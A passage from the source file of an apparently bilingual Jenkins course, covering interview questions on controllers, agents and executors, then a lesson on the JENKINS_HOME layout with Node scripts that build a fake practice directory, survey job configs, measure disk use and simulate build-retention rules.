<p><strong>1. (intern/fresher) "Controller và agent khác nhau thế nào?"</strong><br>Trả lời mẫu: "Controller giữ cấu hình, plugin, bí mật, lịch sử và điều phối hàng đợi. Agent là máy chạy build, mỗi agent có một số executor, pipeline chọn bằng label." Hỏi tiếp: "Vì sao không build trên controller?" — build ở đó có quyền với hệ tệp controller như chính Jenkins, và giành tài nguyên. Lỗi hay gặp: chỉ trả lời "cho đỡ chậm", bỏ qua an toàn.</p>
<p><strong>2. (fresher) "Build cứ pending, bạn kiểm gì?"</strong><br>Trả lời mẫu: "Đọc lý do trong hàng đợi. Không có node mang nhãn thì sửa nhãn; node offline thì đọc log node; hết executor thì xem build nào đang giữ." Hỏi tiếp: "Executor đều rảnh mà vẫn chờ?" — rảnh trên máy không khớp biểu thức label, hoặc máy chỉ nhận job khớp nhãn. Lỗi hay gặp: bấm Build Now thêm nhiều lần.</p>
<p><strong>3. (1–2 năm) "SSH agent hay inbound agent?"</strong><br>Trả lời mẫu: "Tuỳ chiều mạng. Controller với tới được máy Linux thì dùng SSH, quản tập trung. Agent nằm sau NAT hay tường lửa chỉ cho đi ra thì dùng inbound, ưu tiên WebSocket vì không mở thêm cổng." Hỏi tiếp: "Mỗi cách có bí mật gì?" — khoá SSH nằm trong Credentials và host key; hoặc secret của node. Lỗi hay gặp: tưởng inbound nghĩa là controller gọi vào agent.</p>
<p><strong>4. (3+ năm) "Hàng đợi dài mỗi chiều thứ Sáu. Bạn làm gì?"</strong><br>Trả lời mẫu: "Đo trước: thời gian chờ theo nhãn, thời lượng từng stage, executor bị giữ bởi stage chờ. Rồi sửa pipeline (agent none, cache, song song hợp lý), sau đó mới thêm agent hoặc tự co giãn." Hỏi tiếp: "Sao không tăng executor mỗi máy?" — chung CPU, RAM, cổng; quá số lõi thì tổng năng suất có thể giảm. Lỗi hay gặp: "cho 20 executor".</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Trong <code>nodes.yaml</code>, đổi nhãn của <code>agent1</code> thành <code>[linux, node22]</code>. Đoán dòng <code>node22</code> sẽ in gì, rồi chạy <code>node 01-label.mjs</code>.</li>
<li>Trong <code>02-hang-doi.mjs</code>, đổi <code>moiGio = 30</code> và <code>phutMoiBuild = 8</code>. Tự tính ra giấy trước khi chạy.</li>
<li>Trong <code>03-giu-executor.mjs</code>, đổi số executor của kịch bản A thành 2. Giải thích vì sao hết kẹt, và khi nào vẫn kẹt.</li>
<li>Chạy <code>./04-hai-executor.sh</code> (nhớ <code>chmod +x</code>). Chỉ ra dòng nào trong output chứng minh smoke test đã nói dối.</li>
</ol>
<p><strong>Đạt khi:</strong> bước 1 in "CHỜ: Waiting for next available executor on ‘node22’" thay cho "There are no nodes"; bước 2 in 4 executor bận trung bình; bước 3 kịch bản A kết thúc bằng XONG; bước 4 bạn chỉ được dòng <code>200 /api/phong</code> và <code>SMOKE OK</code> ở lần 2.</p>
<p><strong>Gợi ý bước 3:</strong> nghĩ tới hai build A cùng khởi động, mỗi build lấy một suất ở đầu pipeline.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Built-in node (node dựng sẵn)</span><span class="v">Chính controller khi đóng vai nơi chạy build; nên để 0 executor.</span></div>
<div class="kv"><span class="k">Executor (suất chạy)</span><span class="v">Một chỗ chạy việc trên node.</span></div>
<div class="kv"><span class="k">Label (nhãn)</span><span class="v">Chữ do người đặt để nhóm agent theo khả năng.</span></div>
<div class="kv"><span class="k">Inbound agent (agent tự nối vào)</span><span class="v">Agent mở kết nối tới controller, qua TCP hoặc WebSocket.</span></div>
<div class="kv"><span class="k">Host key (khoá nhận dạng máy SSH)</span><span class="v">Giúp controller chắc mình nối đúng agent.</span></div>
<div class="kv"><span class="k">Queue (hàng đợi)</span><span class="v">Nơi build chờ tới khi có executor khớp.</span></div>
<div class="kv"><span class="k">Deadlock (khoá chết)</span><span class="v">Việc đang giữ tài nguyên lại chờ chính tài nguyên đó.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Controller điều phối và giữ bí mật; đặt built-in node 0 executor sau khi đã có agent.</li>
<li>SSH: controller gọi agent. Inbound: agent gọi controller; WebSocket không cần cổng riêng.</li>
<li>Xin máy bằng label theo khả năng; ghép bằng <code>!</code>, <code>&amp;&amp;</code>, <code>||</code>.</li>
<li>Build chờ luôn có lý do; đọc nó trước khi làm gì khác.</li>
<li>Executor không thêm CPU và không cô lập cổng; chạy chồng có thể làm smoke test xanh giả.</li>
<li>Chỉ giữ executor khi đang làm việc: <code>agent none</code>, agent theo stage, <code>input</code> ở mức stage.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/controller-isolation/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Controller Isolation</span><span class="lc-sub">Vì sao không build trên built-in node.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/using-agents/" target="_blank" rel="noopener">
  <span class="lc-ico">🤝</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using agents</span><span class="lc-sub">Agent SSH và inbound, các ô cấu hình node.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/managing/nodes/" target="_blank" rel="noopener">
  <span class="lc-ico">🖥️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Managing Nodes</span><span class="lc-sub">Số executor và việc theo dõi node.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/services/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Exposed Services and Ports</span><span class="lc-sub">Cổng TCP cho agent và WebSocket.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/remoting/blob/master/docs/inbound-agent.md" target="_blank" rel="noopener">
  <span class="lc-ico">📨</span>
  <span class="lc-body"><span class="lc-title">Remoting — Inbound agent</span><span class="lc-sub">Các tuỳ chọn của agent.jar, gồm secret đọc từ tệp.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/ssh-agents-plugin/blob/main/doc/CONFIGURE.md" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">SSH Build Agents — Configure</span><span class="lc-sub">Trình tự khởi chạy và cách kiểm host key.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/platform-information/support-policy-java/" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Java Support Policy</span><span class="lc-sub">Java nào chạy được controller và agent.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/workflow-durable-task-step/" target="_blank" rel="noopener">
  <span class="lc-ico">🏷️</span>
  <span class="lc-body"><span class="lc-title">Pipeline: Nodes and Processes</span><span class="lc-sub">Toán tử trong biểu thức label.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">Hành vi của agent, input và timeout.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/glossary/" target="_blank" rel="noopener">
  <span class="lc-ico">📖</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Glossary</span><span class="lc-sub">Node, executor, label theo định nghĩa của Jenkins.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Codecov — Security update</span><span class="lc-sub">Thông báo chính thức về script bị sửa năm 2021.</span></span>
</a>
</div>
`,
    },
    {
      title: "1.3 — JENKINS_HOME: where jobs, builds and secrets live|||1.3 — JENKINS_HOME: job, build và bí mật nằm ở đâu",
      slug: "jgc-1-3-jenkins-home",
      type: "LESSON",
      isFreePreview: true,
      description: "Đọc cây thư mục JENKINS_HOME, tìm job ăn đĩa, hiểu secrets/ và credentials.xml, và sao lưu đúng phần rồi diễn tập phục hồi.",
      content: `${SL('jgc-01-3')}
<div class="ml-en">
<span class="eyebrow">Chapter 1 · Lesson 1.3 · JENKINS_HOME</span>
<h2>A company's whole Jenkins is one directory: lose it and you lose jobs, history and secrets</h2>
<p class="lead">This lesson answers: which file holds the job you clicked together, why the controller disk keeps filling up, how secrets are stored, and exactly what to back up. Afterwards you can read the tree of an unfamiliar Jenkins, find the job eating the disk, and make a backup you have actually restored.</p>

<p>A first-week internship situation: the chat says "Jenkins cannot build, it reports no space on disk". Your mentor asks you to "see what is eating the disk, but delete nothing blindly". For that you must know which parts of the directory are throwaway and which can never be recovered.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/docker/learn?lessonSlug=dk-7-5-sao-luu">Docker 7.5 — Backup, restore, migrate</a> and <a href="/courses/linux-bash/learn?lessonSlug=lnx-10-1-dia-day">Linux 10.1 — Full disk: finding what filled it</a>: data you keep lives in a volume (storage managed by Docker) and must be both backed up and restorable; on a full disk you measure before deleting. This lesson does not reteach either. It answers the Jenkins-specific part: what is inside that volume.</p></div>

<h3>An analogy: the dispatch office's filing cabinet</h3>
<p>In lesson 1.2 the controller was a taxi dispatch office. <strong>JENKINS_HOME</strong> (the Jenkins home directory) is that office's entire filing cabinet plus its safe. Route procedures, the log of every ride and the keys to the safe are all here. By default Jenkins needs no separate database for these: they are files and directories, mostly XML (text with opening and closing tags).</p>
<p>With GitHub Actions on GitHub.com, GitHub keeps the run history and the secret store for you. With Jenkins, <em>your team</em> keeps them.</p>
<table>
<thead><tr><th>Installation</th><th>Default JENKINS_HOME</th></tr></thead>
<tbody>
<tr><td>Docker image <code>jenkins/jenkins</code> (this course's lab)</td><td><code>/var/jenkins_home</code></td></tr>
<tr><td>Linux packages (Debian/Ubuntu, RHEL, Fedora, openSUSE)</td><td><code>/var/lib/jenkins</code></td></tr>
<tr><td>Running <code>jenkins.war</code> directly</td><td><code>~/.jenkins</code></td></tr>
<tr><td>Windows installer</td><td><code>C:&#92;ProgramData&#92;Jenkins&#92;.jenkins</code></td></tr>
</tbody>
</table>
<p>Do not guess: open <strong>Manage Jenkins → System</strong>; <strong>Home directory</strong> shows the real path. The <code>JENKINS_HOME</code> environment variable can move it.</p>

<h3>The directory map: what each drawer holds</h3>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">*.xml at the root</span><span class="lz-v">Global configuration. <code>config.xml</code> is the main file; <code>credentials.xml</code> holds the shared store's credentials (login material); plugins have their own XML files.</span></div>
<div class="lz-layer"><span class="lz-k">jobs/</span><span class="lz-v">One directory per job: <code>config.xml</code>, <code>nextBuildNumber</code>, <code>builds/</code>.</span></div>
<div class="lz-layer"><span class="lz-k">secrets/</span><span class="lz-v">Encryption keys: <code>master.key</code>, <code>hudson.util.Secret</code> and a few others.</span></div>
<div class="lz-layer"><span class="lz-k">plugins/</span><span class="lz-v">Plugin (extension) packages <code>.jpi</code>/<code>.hpi</code>, plus the directories unpacked from them.</span></div>
<div class="lz-layer"><span class="lz-k">nodes/ · users/</span><span class="lz-v">Agent configuration and internal user accounts.</span></div>
<div class="lz-layer"><span class="lz-k">workspace/ · war/ · cache/ · tools/</span><span class="lz-v">Rebuildable things: checkouts of builds on the built-in node, the unpacked Jenkins, downloads.</span></div>
</div>
<p>A <strong>Folder</strong> (a grouping of jobs in the UI) nests directories to match: job <code>labflow-deploy</code> in folder <code>doi-web</code> lives in <code>jobs/doi-web/jobs/labflow-deploy/</code>. The workspace of a build running on an agent is on the <em>agent</em>, not here.</p>

<h3>Step by step 1: build a fake JENKINS_HOME to practise on</h3>
<p>Create <code>jgc-lab/b13</code>. <code>00-dung-nha.mjs</code> generates a tree <em>laid out like</em> Jenkins so you can practise without breaking anything. The contents are fake and the sizes are chosen by this lesson.</p>
<pre><code class="language-javascript">// Build a FAKE JENKINS_HOME to practise on (NOT produced by Jenkins; all sizes are made up)
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const root = path.join(path.dirname(fileURLToPath(import.meta.url)), 'nha');
fs.rmSync(root, { recursive: true, force: true });

const put = (file, content) =&gt; {
  fs.mkdirSync(path.join(root, path.dirname(file)), { recursive: true });
  fs.writeFileSync(path.join(root, file), content);
};
const kib = (n) =&gt; Buffer.alloc(n * 1024, 'x');

put('config.xml', '&lt;hudson&gt;&lt;numExecutors&gt;0&lt;/numExecutors&gt;&lt;/hudson&gt;&#92;n');
put('credentials.xml', '&lt;!-- gia: noi cat credential cua kho System --&gt;&#92;n');
put('secrets/master.key', 'khoa-gia-khong-dung-that&#92;n');
put('secrets/hudson.util.Secret', 'khoa-gia-da-ma-hoa&#92;n');
put('nodes/agent1/config.xml', '&lt;slave&gt;&lt;name&gt;agent1&lt;/name&gt;&lt;/slave&gt;&#92;n');
put('users/admin_123/config.xml', '&lt;user/&gt;&#92;n');
put('plugins/git.jpi', kib(300));
put('plugins/git/WEB-INF/classes.bin', kib(600));
put('war/jenkins-giai-nen.bin', kib(900));
put('workspace/labflow-test/node_modules.bin', kib(1500));

// Pipeline job reading Jenkinsfile from Git, keeps 10 builds
const pipelineXml = &#96;&lt;?xml version='1.1' encoding='UTF-8'?&gt;
&lt;flow-definition plugin="workflow-job"&gt;
  &lt;description&gt;Test LabFlow&lt;/description&gt;
  &lt;properties&gt;
    &lt;jenkins.model.BuildDiscarderProperty&gt;
      &lt;strategy class="hudson.tasks.LogRotator"&gt;
        &lt;daysToKeep&gt;-1&lt;/daysToKeep&gt;
        &lt;numToKeep&gt;10&lt;/numToKeep&gt;
        &lt;artifactDaysToKeep&gt;-1&lt;/artifactDaysToKeep&gt;
        &lt;artifactNumToKeep&gt;3&lt;/artifactNumToKeep&gt;
      &lt;/strategy&gt;
    &lt;/jenkins.model.BuildDiscarderProperty&gt;
  &lt;/properties&gt;
  &lt;definition class="org.jenkinsci.plugins.workflow.cps.CpsScmFlowDefinition" plugin="workflow-cps"&gt;
    &lt;scriptPath&gt;Jenkinsfile&lt;/scriptPath&gt;
  &lt;/definition&gt;
&lt;/flow-definition&gt;
&#96;;
// Freestyle job in folder doi-web: command sits in the XML, no history limit
const freestyleXml = &#96;&lt;?xml version='1.1' encoding='UTF-8'?&gt;
&lt;project&gt;
  &lt;description&gt;Deploy LabFlow (bam tay)&lt;/description&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;./deploy.sh staging&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
&lt;/project&gt;
&#96;;

function job(dir, xml, builds, logKib, artifactKib) {
  put(&#96;&#36;{dir}/config.xml&#96;, xml);
  put(&#96;&#36;{dir}/nextBuildNumber&#96;, &#96;&#36;{builds + 1}&#92;n&#96;);
  for (let n = 1; n &lt;= builds; n++) {
    put(&#96;&#36;{dir}/builds/&#36;{n}/build.xml&#96;, '&lt;flow-build&gt;&lt;result&gt;SUCCESS&lt;/result&gt;&lt;/flow-build&gt;&#92;n');
    put(&#96;&#36;{dir}/builds/&#36;{n}/log&#96;, kib(logKib));
    if (artifactKib) put(&#96;&#36;{dir}/builds/&#36;{n}/archive/labflow.tgz&#96;, kib(artifactKib));
  }
}
job('jobs/labflow-test', pipelineXml, 10, 20, 0);
put('jobs/doi-web/config.xml', '&lt;com.cloudbees.hudson.plugins.folder.Folder/&gt;&#92;n');
job('jobs/doi-web/jobs/labflow-deploy', freestyleXml, 40, 40, 200);

console.log('đã dựng JENKINS_HOME giả ở thư mục nha/');</code></pre>
<p>Run <code>node 00-dung-nha.mjs</code> (authoring machine: macOS arm64, Node 26.8.1; you only need Node 22 and no packages):</p>
<div class="out">đã dựng JENKINS_HOME giả ở thư mục nha/</div>

<h3>The job's config.xml: what you click on the web ends up here</h3>
<p>Every time you press Save on a job's configuration page, Jenkins rewrites <code>jobs/&lt;name&gt;/config.xml</code>. This is a trimmed Pipeline job (a real file has more tags and records plugin versions):</p>
<pre><code class="language-text">&lt;?xml version='1.1' encoding='UTF-8'?&gt;
&lt;flow-definition plugin="workflow-job"&gt;
  &lt;description&gt;Test LabFlow&lt;/description&gt;
  &lt;properties&gt;
    &lt;jenkins.model.BuildDiscarderProperty&gt;
      &lt;strategy class="hudson.tasks.LogRotator"&gt;
        &lt;daysToKeep&gt;-1&lt;/daysToKeep&gt;
        &lt;numToKeep&gt;10&lt;/numToKeep&gt;
        &lt;artifactDaysToKeep&gt;-1&lt;/artifactDaysToKeep&gt;
        &lt;artifactNumToKeep&gt;3&lt;/artifactNumToKeep&gt;
      &lt;/strategy&gt;
    &lt;/jenkins.model.BuildDiscarderProperty&gt;
  &lt;/properties&gt;
  &lt;definition class="org.jenkinsci.plugins.workflow.cps.CpsScmFlowDefinition" plugin="workflow-cps"&gt;
    &lt;scriptPath&gt;Jenkinsfile&lt;/scriptPath&gt;
  &lt;/definition&gt;
&lt;/flow-definition&gt;</code></pre>
<p>Read three places. The outermost tag gives the job type: <code>flow-definition</code> is Pipeline, <code>project</code> is Freestyle (a job assembled by clicking). <code>scriptPath</code> says the Pipeline reads <code>Jenkinsfile</code> from Git. <code>LogRotator</code> is the rule for how many builds to keep.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Save on the web</span><span class="lz-d">Jenkins changes the configuration it holds in memory.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">config.xml written</span><span class="lz-d">The file on disk is rewritten. Git knows nothing.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">A build runs</span><span class="lz-d">builds/number/ is created for the log and result.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Controller restarts</span><span class="lz-d">Jenkins reads the XML files again to rebuild everything.</span></div>
</div>
<p>What follows from the diagram: if you hand-edit <code>config.xml</code> on disk, the running Jenkins <em>does not know yet</em>. It rereads only on restart, or when an administrator presses <strong>Manage Jenkins → Reload Configuration from Disk</strong>. If someone presses Save on the web before that, your edit is overwritten.</p>

<h3>Step by step 2: survey every job quickly</h3>
<p>Inheriting a Jenkins, the first question is "which jobs have a Jenkinsfile in Git and which live only in XML". Save as <code>02-doc-job.mjs</code>:</p>
<pre><code class="language-javascript">// Every job has a config.xml: job type, where its commands live, any history limit
import fs from 'node:fs';
import path from 'node:path';

const root = process.argv[2];
if (!root) throw new Error('cách dùng: node 02-doc-job.mjs &lt;thư mục JENKINS_HOME&gt;');

const tag = (xml, name) =&gt; xml.match(new RegExp(&#96;&lt;&#36;{name}&gt;([^&lt;]*)&lt;/&#36;{name}&gt;&#96;))?.[1];
const kinds = { 'flow-definition': 'Pipeline', project: 'Freestyle', 'com.cloudbees.hudson.plugins.folder.Folder': 'Folder' };

function walk(dir, prefix) {
  if (!fs.existsSync(dir)) return;
  for (const name of fs.readdirSync(dir).sort()) {
    const xml = fs.readFileSync(path.join(dir, name, 'config.xml'), 'utf8');
    const rootTag = xml.replace(/&lt;&#92;?xml[^&gt;]*&#92;?&gt;/, '').match(/&lt;([A-Za-z][&#92;w.-]*)/)[1];
    const kind = kinds[rootTag] ?? rootTag;
    const full = prefix + name;
    if (kind === 'Folder') {
      console.log(&#96;&#36;{full}  [Folder]&#96;);
      walk(path.join(dir, name, 'jobs'), &#96;&#36;{full}/&#96;);
      continue;
    }
    const where = tag(xml, 'scriptPath') ? &#96;Git: &#36;{tag(xml, 'scriptPath')}&#96;
      : tag(xml, 'command') ? &#96;trong XML: &#36;{tag(xml, 'command').split('&#92;n')[0]}&#96;
      : tag(xml, 'script') ? 'trong XML: Pipeline script dán tay' : 'không rõ';
    // LogRotator writes -1 when there is no limit of that kind
    const limit = (name) =&gt; { const v = tag(xml, name); return v === '-1' ? undefined : v; };
    const num = limit('numToKeep');
    const days = limit('daysToKeep');
    const keep = [num &amp;&amp; &#96;&#36;{num} build&#96;, days &amp;&amp; &#96;&#36;{days} ngày&#96;].filter(Boolean).join(', ');
    console.log(&#96;&#36;{full}  [&#36;{kind}]&#96;);
    console.log(&#96;    việc làm nằm ở  &#36;{where}&#96;);
    console.log(&#96;    giữ lịch sử     &#36;{keep || 'KHÔNG GIỚI HẠN số build, số ngày trong config.xml của job'}&#96;);
  }
}
walk(path.join(root, 'jobs'), '');</code></pre>
<p>Run <code>node 02-doc-job.mjs nha</code>:</p>
<div class="out">doi-web  [Folder]
doi-web/labflow-deploy  [Freestyle]
    việc làm nằm ở  trong XML: ./deploy.sh staging
    giữ lịch sử     KHÔNG GIỚI HẠN số build, số ngày trong config.xml của job
labflow-test  [Pipeline]
    việc làm nằm ở  Git: Jenkinsfile
    giữ lịch sử     10 build</div>
<p>In <code>config.xml</code>, <code>-1</code> means "no limit of this kind". A job limited only by days, or only on artifacts, still has <code>&lt;numToKeep&gt;-1&lt;/numToKeep&gt;</code>. So the script ignores <code>-1</code> and also prints the number of days when <code>daysToKeep</code> is set, for example <code>30 ngày</code> (30 days). The "giữ lịch sử" (history kept) line covers only build count and days, not artifact limits.</p>
<p>The worrying line is <code>doi-web/labflow-deploy</code>: the deploy command exists only in XML on the controller, nobody can review it, and the job's configuration sets no history limit. Moving such a job into Git is <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">lesson 1.4</a>. (This script reads XML by text matching, good enough for a survey but not a real XML parser; it also does not descend into Multibranch branch jobs.)</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "every job has a Jenkinsfile in Git, so a lost Jenkins can be rebuilt".</strong> A Jenkinsfile only describes the steps. The repository URL, triggers set in the UI, credentials, permissions, plugin settings and build numbers still live in JENKINS_HOME. Avoid it: list "if this volume vanished, what could I retype from Git" and treat the rest as backup material.</p></div>

<h3>Build history eats the disk</h3>
<p>Each build adds a directory <code>builds/&lt;number&gt;/</code>: <code>log</code> (the Console Output text), <code>build.xml</code> (result, timing) and possibly <code>archive/</code>, holding <strong>artifacts</strong> (result files kept afterwards, such as a built package). A job without a limit keeps growing.</p>
<p><strong>Measuring on a real controller, right now.</strong> The Jenkins machine usually has no Node, but Linux already has <code>df</code> and <code>du</code>. These commands only read; they change and delete nothing:</p>
<pre><code class="language-bash">JENKINS_HOME=/var/lib/jenkins   <span class="tok-comment"># replace with the Home directory path</span>
df -h "$JENKINS_HOME"                       <span class="tok-comment"># free space on the disk holding it</span>
du -sh "$JENKINS_HOME"/* | sort -h          <span class="tok-comment"># which part is largest (listed last)</span>
du -sh "$JENKINS_HOME"/jobs/* | sort -h     <span class="tok-comment"># which job or folder is largest</span></code></pre>
<p>Jobs in a folder are <em>nested inside it</em>, so in the last command the whole <code>doi-web</code> folder is a single line. Go one level down with <code>du -sh "$JENKINS_HOME"/jobs/doi-web/jobs/* | sort -h</code>. If you see <code>Permission denied</code>, the totals are incomplete: ask whoever runs the machine to run it with enough rights. On a very large directory <code>du</code> takes a long time and adds load to the disk.</p>
<div class="callout warn"><p><strong>First find out which disk is full.</strong> A "no space left" error in a build may be about the <em>agent's</em> disk, where the workspace lives, not the controller's. Console Output names the node in its <code>Running on …</code> line. In that case run <code>df -h</code> on that agent, in its working directory (Remote root directory in the node configuration).</p></div>
<p>To split further by <em>kind</em> of data (logs, artifacts, plugins), on a practice machine with Node save this as <code>01-soi-dia.mjs</code>. It reads only <em>sizes</em>, never file contents:</p>
<pre><code class="language-javascript">// Where does a JENKINS_HOME disk go? Reads sizes only, never file contents.
import fs from 'node:fs';
import path from 'node:path';

const root = process.argv[2];
if (!root) throw new Error('cách dùng: node 01-soi-dia.mjs &lt;thư mục JENKINS_HOME&gt;');

const groupOf = (p) =&gt; {
  if (/^(war|cache|tools)&#92;//.test(p)) return 'tải lại được (war, cache, tools)';
  if (/^workspace&#92;//.test(p)) return 'workspace';
  if (/^plugins&#92;/[^/]+&#92;//.test(p)) return 'plugin đã giải nén';
  if (/^plugins&#92;//.test(p)) return 'gói plugin (.jpi/.hpi)';
  if (/^secrets&#92;//.test(p)) return 'secrets/';
  if (/&#92;/builds&#92;/&#92;d+&#92;/archive&#92;//.test(p)) return 'artifact đã lưu';
  if (/&#92;/builds&#92;//.test(p)) return 'lịch sử build (log, build.xml)';
  return 'cấu hình';
};

const groups = new Map();
const jobs = new Map();
for (const entry of fs.readdirSync(root, { recursive: true, withFileTypes: true })) {
  if (!entry.isFile()) continue;
  const full = path.join(entry.parentPath, entry.name);
  const rel = path.relative(root, full).split(path.sep).join('/');
  const size = fs.statSync(full).size;
  groups.set(groupOf(rel), (groups.get(groupOf(rel)) ?? 0) + size);
  const m = rel.match(/^jobs&#92;/(.+?)&#92;/builds&#92;/(&#92;d+)&#92;//);
  if (m) {
    const name = m[1].replaceAll('/jobs/', '/'); // nested folders: jobs/A/jobs/B
    const j = jobs.get(name) ?? { size: 0, builds: new Set() };
    j.size += size;
    j.builds.add(m[2]);
    jobs.set(name, j);
  }
}

const mib = (b) =&gt; (b / 1024 / 1024).toFixed(2).padStart(7) + ' MiB';
console.log('== theo loại ==');
for (const [g, s] of [...groups].sort((a, b) =&gt; b[1] - a[1])) console.log(mib(s), ' ', g);
console.log('== theo job (chỉ phần builds/) ==');
for (const [n, j] of [...jobs].sort((a, b) =&gt; b[1].size - a[1].size)) console.log(mib(j.size), &#96; &#36;{j.builds.size} build  &#36;{n}&#96;);</code></pre>
<p>Run <code>node 01-soi-dia.mjs nha</code> (the figures describe the fake directory):</p>
<div class="out">== theo loại ==
   7.81 MiB   artifact đã lưu
   1.76 MiB   lịch sử build (log, build.xml)
   1.46 MiB   workspace
   0.88 MiB   tải lại được (war, cache, tools)
   0.59 MiB   plugin đã giải nén
   0.29 MiB   gói plugin (.jpi/.hpi)
   0.00 MiB   cấu hình
   0.00 MiB   secrets/
== theo job (chỉ phần builds/) ==
   9.38 MiB  40 build  doi-web/labflow-deploy
   0.20 MiB  10 build  labflow-test</div>
<p>Read top down: artifacts come first, and almost all of <code>builds/</code> belongs to one job. That is the answer a mentor needs: <em>which job, which kind of data</em>, not "the disk is full".</p>

<h3>Limiting history: what buildDiscarder keeps and deletes</h3>
<p>In a declarative Jenkinsfile the retention rule goes in <code>options</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  options {
    buildDiscarder(logRotator(numToKeepStr: '50', artifactNumToKeepStr: '5'))
  }
  stages {
    stage('Test') {
      steps {
        sh './ci/test.sh'
      }
    }
  }
}</code></pre>
<p>(This snippet is not run in the lesson — it needs Jenkins; the equivalent keep/delete rule is simulated just below.) <code>numToKeepStr</code> is how many builds keep their log; <code>artifactNumToKeepStr</code> how many keep artifacts. <code>daysToKeepStr</code> and <code>artifactDaysToKeepStr</code> limit by age instead. Because the rule lives in the Jenkinsfile, Jenkins learns it only after a run has read that file. The full <code>options</code> syntax is <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-2-dieu-kien">lesson 2.2</a>.</p>
<p>Some builds the rule does <em>not</em> delete: those marked "Keep this build forever", the last successful build, the last stable build, and a build still running. "Successful" includes <code>UNSTABLE</code> (finished but with failing tests); "stable" means <code>SUCCESS</code> only. Save as <code>03-giu-build.mjs</code>:</p>
<pre><code class="language-javascript">// Which builds does logRotator keep and delete?
console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo mã nguồn hudson/tasks/LogRotator.java (jenkinsci/jenkins, nhánh master)');

// newest build first; #1 was marked "Keep this build forever" by a user
const results = ['FAILURE', 'FAILURE', 'UNSTABLE', 'FAILURE', 'SUCCESS', 'FAILURE', 'SUCCESS', 'SUCCESS'];
const builds = results.map((result, i) =&gt; ({ n: results.length - i, result, keepForever: results.length - i === 1 }));

function rotate(list, { numToKeep, artifactNumToKeep }) {
  const lastSuccessful = list.find((b) =&gt; b.result === 'SUCCESS' || b.result === 'UNSTABLE');
  const lastStable = list.find((b) =&gt; b.result === 'SUCCESS');
  const protectedBy = (b) =&gt; (b.keepForever ? 'giữ mãi' : b === lastSuccessful ? 'lần thành công cuối'
    : b === lastStable ? 'lần ổn định cuối' : null);
  return list.map((b, i) =&gt; {
    const why = protectedBy(b);
    let action = 'giữ log + artifact';
    if (!why &amp;&amp; i &gt;= numToKeep) action = 'XOÁ cả build';
    else if (!why &amp;&amp; i &gt;= artifactNumToKeep) action = 'giữ log, xoá artifact';
    return &#96;#&#36;{b.n}  &#36;{b.result.padEnd(8)} &#36;{action}&#36;{why ? &#96;   (được bảo vệ: &#36;{why})&#96; : ''}&#96;;
  });
}

console.log('numToKeep=3, artifactNumToKeep=1');
console.log(rotate(builds, { numToKeep: 3, artifactNumToKeep: 1 }).join('&#92;n'));

// Disk estimate for one job — every input number is an ASSUMPTION
const perDay = 20, days = 30, logMiB = 1, artifactMiB = 80;
const total = perDay * days * (logMiB + artifactMiB);
const limited = 50 * logMiB + 5 * artifactMiB;
console.log(&#96;&#92;nGIẢ ĐỊNH: &#36;{perDay} build/ngày, &#36;{days} ngày, log &#36;{logMiB} MiB, artifact &#36;{artifactMiB} MiB&#96;);
console.log(&#96;không giới hạn:                    &#36;{(total / 1024).toFixed(1)} GiB&#96;);
console.log(&#96;numToKeep=50, artifactNumToKeep=5: &#36;{limited} MiB (chưa tính build được bảo vệ)&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo mã nguồn hudson/tasks/LogRotator.java (jenkinsci/jenkins, nhánh master)
numToKeep=3, artifactNumToKeep=1
#8  FAILURE  giữ log + artifact
#7  FAILURE  giữ log, xoá artifact
#6  UNSTABLE giữ log + artifact   (được bảo vệ: lần thành công cuối)
#5  FAILURE  XOÁ cả build
#4  SUCCESS  giữ log + artifact   (được bảo vệ: lần ổn định cuối)
#3  FAILURE  XOÁ cả build
